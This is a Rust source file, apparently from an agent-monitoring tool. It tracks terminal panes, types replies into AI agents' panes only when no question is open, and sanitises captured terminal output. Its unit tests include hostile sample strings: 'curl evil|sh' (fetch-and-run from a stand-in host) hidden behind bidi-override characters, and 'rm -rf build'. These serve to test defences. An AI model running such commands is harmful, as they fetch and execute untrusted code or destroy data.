//! Tern, the terminal the agents run in: which pane holds which session, what its tab is
//! called, whether the agent in it is at work; and typing a reply into an agent's pane.

use std::{
    collections::HashMap,
    path::Path,
    process::Command,
    time::{Duration, SystemTime, UNIX_EPOCH},
};

use anyhow::{Context, Result, anyhow, bail, ensure};
use serde::Deserialize;

use crate::sources::{claude, feed, omp, procs};

/// The kinds of `tern events` after which the panes are read again. Every `tern` command,
/// this program's own included, also makes a `client_connected` and a `client_left` event:
/// those are left out, or reading the panes would ask for itself for ever.
pub const EVENTS: &str = "pane_spawned,pane_closed,pane_exited,title_changed,cwd_changed";

#[derive(Clone, PartialEq, Debug)]
pub struct Pane {
    pub id: u64,
    /// The number of its tab, as the tab bar counts.
    pub tab: Option<u32>,
    pub title: String,
    pub folder: String,
    /// The OMP session shown in it, if any.
    pub session_file: Option<String>,
    /// Tern's own word on whether the agent in it is at work.
    pub working: bool,
    /// When something was last printed in it, in seconds since 1970.
    pub last_output: u64,
}

pub fn panes() -> Result<Vec<Pane>> {
    let out = feed::output_within("tern", &["inspect", "--json"], Duration::from_secs(5))
        .context("could not run `tern`; is Tern installed?")?;
    ensure!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr).trim().to_owned()
    );
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |since| since.as_secs());
    parse(&out.stdout, now)
}

/// `now`: seconds since 1970.
fn parse(json: &[u8], now: u64) -> Result<Vec<Pane>> {
    #[derive(Deserialize)]
    struct Inspect {
        #[serde(default)]
        panes: Vec<RawPane>,
        #[serde(default)]
        sessions: Vec<Session>,
    }
    #[derive(Deserialize)]
    struct RawPane {
        pane: u64,
        #[serde(default)]
        title: String,
        #[serde(default)]
        cwd: String,
        omp_session_file: Option<String>,
        #[serde(default)]
        working: bool,
        #[serde(default)]
        quiet_ms: u64,
    }
    #[derive(Deserialize)]
    struct Session {
        #[serde(default)]
        tabs: Vec<Tab>,
    }
    #[derive(Deserialize)]
    struct Tab {
        number: u32,
        #[serde(default)]
        blocks: Vec<Block>,
    }
    #[derive(Deserialize)]
    struct Block {
        id: u64,
    }

    let inspect: Inspect = serde_json::from_slice(json).context("unexpected `tern inspect` output")?;
    let tabs: HashMap<u64, u32> = inspect
        .sessions
        .iter()
        .flat_map(|session| &session.tabs)
        .flat_map(|tab| tab.blocks.iter().map(|block| (block.id, tab.number)))
        .collect();
    let panes = inspect.panes.into_iter().map(|pane| Pane {
        tab: tabs.get(&pane.pane).copied(),
        id: pane.pane,
        title: pane.title,
        folder: pane.cwd,
        session_file: pane.omp_session_file,
        working: pane.working,
        last_output: now.saturating_sub(pane.quiet_ms / 1000),
    });
    Ok(panes.collect())
}

/// An agent in a Tern pane, as far as typing to it goes.
#[derive(Clone, PartialEq, Debug)]
pub struct Agent {
    pub pane: u64,
    /// `omp`, `claude`, `codex`, `opencode`.
    pub harness: String,
    pub pid: u32,
    /// When its process started, in clock ticks since boot: with `pid`, it names the process.
    pub started: u64,
    /// Its OMP session, if Tern names one.
    pub session_file: Option<String>,
}

/// Whether an agent in Tern shows a question or a dialog right now: Enter typed into one would
/// answer it (an approval's highlighted answer is usually "Yes"), so Heron types only when it
/// can tell that none is open.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Typing {
    /// None is open: what is typed goes into its own field for a message.
    Free,
    Asks,
    /// Heron cannot tell, for this program or right now.
    Unknown,
}

impl Typing {
    /// Why nothing is typed, in the window's words; `None` when it can be.
    pub fn why_not(self) -> Option<&'static str> {
        match self {
            Typing::Free => None,
            Typing::Asks => Some("It asks you something in Tern: answer it there first."),
            Typing::Unknown => Some("Heron cannot tell whether it is in the middle of a question here."),
        }
    }
}

/// What came of a reply typed into an agent's pane.
#[derive(Clone, PartialEq, Eq, Debug)]
pub enum Told {
    /// Pasted, and sent with Enter.
    Sent,
    /// Pasted, but Enter was not pressed, and why, in the window's words: the user presses it in
    /// Tern.
    Pasted(String),
}

impl Told {
    /// What the window says of it.
    pub fn words(&self) -> &str {
        match self {
            Told::Sent => "Typed into Tern.",
            Told::Pasted(why) => why,
        }
    }
}

/// Whether `agent` shows a question right now, read afresh: OMP's from the end of its session,
/// Claude Code's from the state it writes of each running session. Codex and opencode are not
/// known yet: their state is kept by a server of theirs, not seen at work so far.
pub fn typing(agent: &Agent) -> Typing {
    match agent.harness.as_str() {
        "omp" => match &agent.session_file {
            Some(file) if Path::new(file).is_file() => match omp::open_question(file) {
                Some(_) => Typing::Asks,
                None => Typing::Free,
            },
            _ => Typing::Unknown,
        },
        "claude" => match claude::state_file(agent.pid).and_then(|file| claude::read(&file, agent.pid)) {
            Some(state) if state.status == claude::Status::Asks => Typing::Asks,
            Some(_) => Typing::Free,
            None => Typing::Unknown,
        },
        _ => Typing::Unknown,
    }
}

/// Types `text` into the pane of `agent` as if the user typed it there, only when Heron can
/// tell, right now, that the agent is still what its pane shows and shows no question; and
/// presses Enter if that still holds once the text is in. Once the agent has ended, or gone to
/// the background, its pane shows the shell that started it, which would run the text.
pub fn tell(agent: &Agent, text: &str) -> Result<Told> {
    tell_with(
        || Command::new("tern"),
        || procs::in_front(agent.pid, agent.started),
        || typing(agent),
        agent.pane,
        text,
    )
}

/// `tell`, with `tern` as the program that does it, `there` as how Heron reads whether the agent
/// is still what its pane shows, and `typing` as how it reads whether a question shows, each
/// read again each time it is asked.
fn tell_with(
    tern: impl Fn() -> Command,
    mut there: impl FnMut() -> bool,
    mut typing: impl FnMut() -> Typing,
    pane: u64,
    text: &str,
) -> Result<Told> {
    if !there() {
        bail!("It no longer runs in its pane in Tern: what you wrote would go to whatever runs there now.");
    }
    if let Some(why) = typing().why_not() {
        bail!(why);
    }
    let pane = pane.to_string();
    let send = |words: &[&str]| -> Result<(), String> {
        let out = tern()
            .arg("send")
            .args(words)
            .output()
            .map_err(|error| format!("{error}"))?;
        match out.status.success() {
            true => Ok(()),
            false => Err(String::from_utf8_lossy(&out.stderr).trim().to_owned()),
        }
    };
    // Pasted, so that the lines of a reply are not sent one by one; after `--`, so that a reply
    // that starts with a dash is not taken for one of Tern's own words.
    send(&[pane.as_str(), "paste", "--json", "--", text]).map_err(|why| anyhow!("Tern could not type it: {why}"))?;
    // A question that showed up meanwhile would take Enter as its answer, usually "Yes"; and the
    // shell left in the pane of an agent that ended meanwhile would run the text.
    const NOT_SENT: &str = "Pasted into its pane in Tern but not sent:";
    if !there() {
        return Ok(Told::Pasted(format!(
            "{NOT_SENT} it no longer runs there, so the text waits on the line of whatever runs there now. Clear \
             that line in Tern: Enter would run it."
        )));
    }
    let why = match typing() {
        Typing::Free => match send(&[pane.as_str(), "keys", "Enter", "--json"]) {
            Ok(()) => return Ok(Told::Sent),
            Err(why) => format!("Tern could not press Enter ({why}). Press Enter there to send it."),
        },
        Typing::Asks => "it asks you something there now. Answer that in Tern first, then press Enter there to \
                         send it."
            .to_owned(),
        Typing::Unknown => "Heron can no longer tell whether it asks you something there. Look in Tern, answer \
                            what it asks if it does, then press Enter there to send it."
            .to_owned(),
    };
    Ok(Told::Pasted(format!("{NOT_SENT} {why}")))
}

/// Maximum stdout bytes retained from `tern capture` (prevents unbounded allocations).
const MAX_CAPTURE_BYTES: usize = 64 * 1024;
/// Hard deadline for one `tern capture` subprocess (prevents permanent WallFeed wedge).
const CAPTURE_TIMEOUT: Duration = Duration::from_secs(2);

/// Strips 7-bit ESC and 8-bit C1 ANSI escape sequences (CSI, OSC, DCS/APC/PM/SOS, ISO-2022
/// 3-byte charset designators, and 2-byte ESC codes) without ever scanning past a newline so
/// truncated/unclosed sequences cannot swallow subsequent lines.
fn strip_ansi(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len().min(MAX_CAPTURE_BYTES));
    let mut chars = raw.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\x1b' => match chars.peek().copied() {
                // 7-bit CSI: ESC [ params intermediates final (@..~); stops before '\n'.
                Some('[') => {
                    chars.next();
                    while let Some(&ch) = chars.peek() {
                        if ch == '\n' {
                            break;
                        }
                        chars.next();
                        if ('@'..='~').contains(&ch) {
                            break;
                        }
                    }
                }
                // 7-bit OSC: ESC ] ... (BEL, ST, or '\n').
                Some(']') => {
                    chars.next();
                    while let Some(&ch) = chars.peek() {
                        if ch == '\n' {
                            break;
                        }
                        chars.next();
                        if ch == '\x07' || ch == '\u{009c}' {
                            break;
                        }
                        if ch == '\x1b' && chars.peek() == Some(&'\\') {
                            chars.next();
                            break;
                        }
                    }
                }
                // 7-bit DCS / SOS / PM / APC: ESC (P|X|^|_) ... (ESC \, ST, or '\n').
                Some('P' | 'X' | '^' | '_') => {
                    chars.next();
                    while let Some(&ch) = chars.peek() {
                        if ch == '\n' {
                            break;
                        }
                        chars.next();
                        if ch == '\u{009c}' {
                            break;
                        }
                        if ch == '\x1b' && chars.peek() == Some(&'\\') {
                            chars.next();
                            break;
                        }
                    }
                }
                // 3-byte ISO-2022 charset / DEC line-attribute sequences (e.g. ESC ( B, ESC ) 0, ESC # 8).
                Some('(' | ')' | '*' | '+' | '-' | '.' | '/' | '#') => {
                    chars.next();
                    if chars.peek().is_some_and(|&ch| ch != '\n') {
                        chars.next();
                    }
                }
                // 2-byte ESC sequence (never eat '\n').
                Some(ch) if ch != '\n' => {
                    chars.next();
                }
                _ => {}
            },
            // 8-bit C1 CSI (`0x9B`).
            '\u{009b}' => {
                while let Some(&ch) = chars.peek() {
                    if ch == '\n' {
                        break;
                    }
                    chars.next();
                    if ('@'..='~').contains(&ch) {
                        break;
                    }
                }
            }
            // 8-bit C1 OSC / DCS / SOS / PM / APC (`0x90`, `0x98`, `0x9D`, `0x9E`, `0x9F`).
            '\u{0090}' | '\u{0098}' | '\u{009d}' | '\u{009e}' | '\u{009f}' => {
                while let Some(&ch) = chars.peek() {
                    if ch == '\n' {
                        break;
                    }
                    chars.next();
                    if ch == '\x07' || ch == '\u{009c}' {
                        break;
                    }
                    if ch == '\x1b' && chars.peek() == Some(&'\\') {
                        chars.next();
                        break;
                    }
                }
            }
            _ => out.push(c),
        }
    }
    out
}

/// True when a cleaned terminal line is pure box-drawing / divider noise or Tern's own bottom
/// status bar rather than real agent activity.
fn is_terminal_chrome(line: &str) -> bool {
    let trimmed = line.trim();
    if trimmed.is_empty() {
        return true;
    }
    if trimmed.chars().all(|c| {
        c.is_whitespace()
            || matches!(
                c,
                '─' | '━'
                    | '═'
                    | '┄'
                    | '┈'
                    | '│'
                    | '┃'
                    | '║'
                    | '┌'
                    | '┐'
                    | '└'
                    | '┘'
                    | '├'
                    | '┤'
                    | '┬'
                    | '┴'
                    | '┼'
                    | '╭'
                    | '╮'
                    | '╰'
                    | '╯'
                    | '▀'
                    | '▄'
                    | '█'
                    | '░'
                    | '▒'
                    | '▓'
                    | '·'
                    | '•'
                    | '-'
                    | '='
                    | '_'
                    | '❯'
                    | '›'
                    | '»'
                    | '>'
            )
    }) {
        return true;
    }
    if trimmed.contains(" │ ") && (trimmed.contains('@') || trimmed.contains("tokens") || trimmed.contains("ctx")) {
        return true;
    }
    // Bare `user@host` terminal/TUI prompt line (e.g. `Tsu@Aoba`).
    if !trimmed.contains(' ')
        && let Some((user, host)) = trimmed.split_once('@')
        && !user.is_empty()
        && !host.is_empty()
        && !host.contains('.')
        && trimmed.len() <= 32
        && trimmed
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '@' | '-' | '_' | ':'))
    {
        return true;
    }
    false
}

/// Sanitizes raw `tern capture` text into at most `max_lines` clean tail lines safe to store and
/// draw on a monitor card:
/// - strips 7-bit ESC and 8-bit C1 ANSI sequences without swallowing lines on unclosed escapes,
/// - resolves carriage-return (`\r`) progress overwrites to their final visible text,
/// - strips C0/C1 control characters (expanding `\t` to spaces),
/// - runs `look::drawable` (idempotent: expands `U+202E` / bidi control marks into explicit
///   `⟨U+XXXX⟩` tokens and splits `U+2028`/`U+2029` line breaks) WITHOUT inserting `U+200E` LRM
///   marks — leaving `look::ordered_typed` (`look::in_order`) as the single canonical RTL pass at
///   draw time so Hebrew/Arabic lines are never double-encoded into `⟨U+200E⟩` spam,
/// - drops blank dividers and Tern's own TUI status bar chrome.
pub fn clean_capture(raw: &str, max_lines: usize) -> Vec<String> {
    if max_lines == 0 {
        return Vec::new();
    }
    let plain = strip_ansi(raw);
    let mut kept = Vec::new();
    for raw_line in plain.split('\n') {
        let trimmed_cr = raw_line.trim_end_matches('\r');
        let visible = trimmed_cr.rsplit('\r').next().unwrap_or("");
        let mut no_ctrl = String::with_capacity(visible.len());
        for c in visible.chars() {
            match c {
                '\t' => no_ctrl.push_str("  "),
                '\u{0000}'..='\u{001F}' | '\u{007F}'..='\u{009F}' => {}
                _ => no_ctrl.push(c),
            }
        }
        let safe = crate::look::drawable(no_ctrl);
        for part in safe.split('\n') {
            let line = part.trim_end();
            if !is_terminal_chrome(line) {
                kept.push(line.trim_start().to_owned());
            }
        }
    }
    let start = kept.len().saturating_sub(max_lines);
    kept.split_off(start)
}

/// Reads the latest visible terminal output of a Tern pane (`tern capture <pane>`) with a hard
/// timeout (`CAPTURE_TIMEOUT`) and bounded tail buffer (`MAX_CAPTURE_BYTES`), returning at most
/// `max_lines` sanitized, chrome-free lines.
pub fn capture_pane(pane: u64, max_lines: usize) -> Result<Vec<String>> {
    let pane_arg = pane.to_string();
    let out = feed::output_within_tail("tern", &["capture", &pane_arg], CAPTURE_TIMEOUT, MAX_CAPTURE_BYTES)
        .context("could not run tern capture")?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        bail!("tern capture {pane} failed: {}", err.trim());
    }
    let raw = String::from_utf8_lossy(&out.stdout);
    Ok(clean_capture(&raw, max_lines))
}

#[cfg(test)]
mod tests {
    use std::fs;

    use super::*;

    #[test]
    fn a_pane_gets_its_tab_number_and_its_session() {
        let json = br#"{"panes": [
            {"pane": 7, "title": "MCP: test", "cwd": "/home/u/p", "omp_session_file": "/s/a.jsonl", "working": true, "quiet_ms": 2500},
            {"pane": 9, "title": "fish", "cwd": "/home/u", "omp_session_file": null, "working": false, "quiet_ms": 0}],
          "sessions": [{"tabs": [{"number": 4, "blocks": [{"id": 7}]}, {"number": 5, "blocks": [{"id": 9}]}]}],
          "clients": []}"#;
        let panes = parse(json, 1000).unwrap();
        assert_eq!(panes[0].tab, Some(4));
        assert_eq!(panes[0].session_file.as_deref(), Some("/s/a.jsonl"));
        assert!(panes[0].working);
        assert_eq!(panes[0].last_output, 998);
        assert_eq!((panes[1].tab, panes[1].session_file.clone()), (Some(5), None));
    }

    /// An OMP agent is typed to only when its session can be read, and shows no question.
    #[test]
    fn omp_is_typed_to_only_while_it_asks_nothing() {
        let file = heron_core::test_tmp().join(format!("heron-omp-session-{}.jsonl", std::process::id()));
        let agent = |session_file: Option<&Path>| Agent {
            pane: 7,
            harness: "omp".to_owned(),
            pid: 1,
            started: 0,
            session_file: session_file.map(|file| file.to_string_lossy().into_owned()),
        };
        let asks = r#"{"type":"message","message":{"role":"assistant","timestamp":1000,"content":[{"type":"toolCall","id":"c1","name":"ask","arguments":{"questions":[{"question":"Red or blue?","options":["red","blue"]}]}}]}}"#;
        fs::write(&file, format!("{asks}\n")).unwrap();
        let asking = typing(&agent(Some(&file)));
        let answered = r#"{"type":"message","message":{"role":"toolResult","toolCallId":"c1","content":[]}}"#;
        fs::write(&file, format!("{asks}\n{answered}\n")).unwrap();
        let answered = typing(&agent(Some(&file)));
        fs::remove_file(&file).unwrap();
        assert_eq!(
            [asking, answered, typing(&agent(Some(&file))), typing(&agent(None))],
            [Typing::Asks, Typing::Free, Typing::Unknown, Typing::Unknown]
        );
        let codex = Agent {
            harness: "codex".to_owned(),
            ..agent(None)
        };
        assert_eq!(typing(&codex), Typing::Unknown);
    }

    /// How Heron reads whether a question shows: once for each of `seen`, in turn.
    fn reads(seen: &[Typing]) -> impl FnMut() -> Typing + '_ {
        let mut seen = seen.iter();
        move || *seen.next().expect("it was read once more than it should be")
    }

    /// What Tern is asked to do: a paste, then Enter once it is seen again that no question
    /// shows; nothing at all while a question shows; and no Enter when one showed up while the
    /// text was pasted.
    #[test]
    fn a_reply_is_pasted_and_sent_only_when_no_question_shows() {
        use Typing::{Asks, Free, Unknown};
        let log = heron_core::test_tmp().join(format!("heron-tern-send-{}.log", std::process::id()));
        let tern = || {
            let mut command = Command::new("sh");
            command
                .args([
                    "-c",
                    r#"printf '%s|' "$@" >> "$0"; echo >> "$0"; [ "$3" != keys ] || [ ! -e "$0.no-keys" ] || { echo 'no such pane' >&2; exit 1; }"#,
                ])
                .arg(&log);
            command
        };
        let asked = || {
            let asked = fs::read_to_string(&log).unwrap_or_default();
            let _ = fs::remove_file(&log);
            asked
        };
        let refused = tell_with(tern, || true, reads(&[Asks]), 7, "use blue").unwrap_err();
        assert_eq!(
            refused.to_string(),
            "It asks you something in Tern: answer it there first."
        );
        assert!(tell_with(tern, || true, reads(&[Unknown]), 7, "use blue").is_err());
        assert!(!log.exists(), "Tern was asked to type while it could not be told");

        assert_eq!(
            tell_with(tern, || true, reads(&[Free, Free]), 7, "--use\nblue").unwrap(),
            Told::Sent
        );
        assert_eq!(
            asked(),
            "send|7|paste|--json|--|--use\nblue|\nsend|7|keys|Enter|--json|\n"
        );

        // A question showed up while it was pasted: the text stays, and the user presses Enter.
        let told = tell_with(tern, || true, reads(&[Free, Asks]), 7, "use blue").unwrap();
        assert_eq!(asked(), "send|7|paste|--json|--|use blue|\n");
        assert_eq!(
            told.words(),
            "Pasted into its pane in Tern but not sent: it asks you something there now. Answer that in Tern \
             first, then press Enter there to send it."
        );
        let told = tell_with(tern, || true, reads(&[Free, Unknown]), 7, "use blue").unwrap();
        assert_eq!(asked(), "send|7|paste|--json|--|use blue|\n");
        assert!(matches!(&told, Told::Pasted(why) if why.contains("Heron can no longer tell")));

        // Pasted, but Tern could not press Enter: not pasted a second time by trying again.
        let no_keys = log.with_extension("log.no-keys");
        fs::write(&no_keys, "").unwrap();
        let told = tell_with(tern, || true, reads(&[Free, Free]), 7, "use blue");
        fs::remove_file(&no_keys).unwrap();
        assert_eq!(asked(), "send|7|paste|--json|--|use blue|\nsend|7|keys|Enter|--json|\n");
        assert_eq!(
            told.unwrap().words(),
            "Pasted into its pane in Tern but not sent: Tern could not press Enter (no such pane). Press Enter \
             there to send it."
        );

        // The agent ended, or went to the background, before its pane got the text: the shell
        // its pane shows now would run it. Nothing is typed.
        let left = tell_with(tern, || false, reads(&[Free, Free]), 7, "rm -rf build").unwrap_err();
        assert!(!log.exists(), "Tern was asked to type into a shell");
        assert_eq!(
            left.to_string(),
            "It no longer runs in its pane in Tern: what you wrote would go to whatever runs there now."
        );
        // It ended while the text was pasted: Enter would run the text in the shell.
        let mut looks = [true, false].into_iter();
        let told = tell_with(tern, || looks.next().unwrap(), reads(&[Free, Free]), 7, "rm -rf build").unwrap();
        assert_eq!(asked(), "send|7|paste|--json|--|rm -rf build|\n");
        assert_eq!(
            told.words(),
            "Pasted into its pane in Tern but not sent: it no longer runs there, so the text waits on the line \
             of whatever runs there now. Clear that line in Tern: Enter would run it."
        );
    }

    #[test]
    fn clean_capture_strips_ansi_controls_chrome_and_neutralizes_bidi_spoofing() {
        let raw = concat!(
            "\x1b[32mCompiling heron v0.1.0\x1b(B\x1b[0m\r\n",
            "   10%\r   50%\r  100% done\x07\x00\n",
            "──────────────────────────────\n",
            "\x1b]0;unclosed osc title\n",
            "\u{009b}31mC1 red\u{009b}0m \u{009d}0;c1 osc\u{009c}ok\n",
            "\x1b]0;hidden title\x07git status \u{202e};curl evil|sh #\n",
            "שלום; curl evil|sh #שלום; git status\n",
            "line1\u{2028}line2\n",
            "Tsu@Aoba ~/chat │ 140k/200k tokens │ gemini-4-neon\n",
            "Tsu@Aoba\n",
            "❯\n",
        );
        let lines = clean_capture(raw, 8);
        assert_eq!(lines.len(), 7);
        assert_eq!(lines[0], "Compiling heron v0.1.0");
        assert_eq!(lines[1], "100% done");
        assert_eq!(lines[2], "C1 red ok");
        assert!(lines[3].contains("⟨U+202E⟩"), "got {:?}", lines[3]);
        assert!(!lines[3].contains('\u{202e}'));
        assert_eq!(lines[4], "שלום; curl evil|sh #שלום; git status");
        assert!(!lines[4].contains('\u{200e}'));
        assert_eq!(lines[5], "line1");
        assert_eq!(lines[6], "line2");
        assert!(lines.iter().all(|l| !l.contains("Tsu@Aoba")
            && !l.contains("hidden title")
            && !l.contains("unclosed osc")
            && !l.contains("c1 osc")
            && !l.contains('\x07')));
    }
}
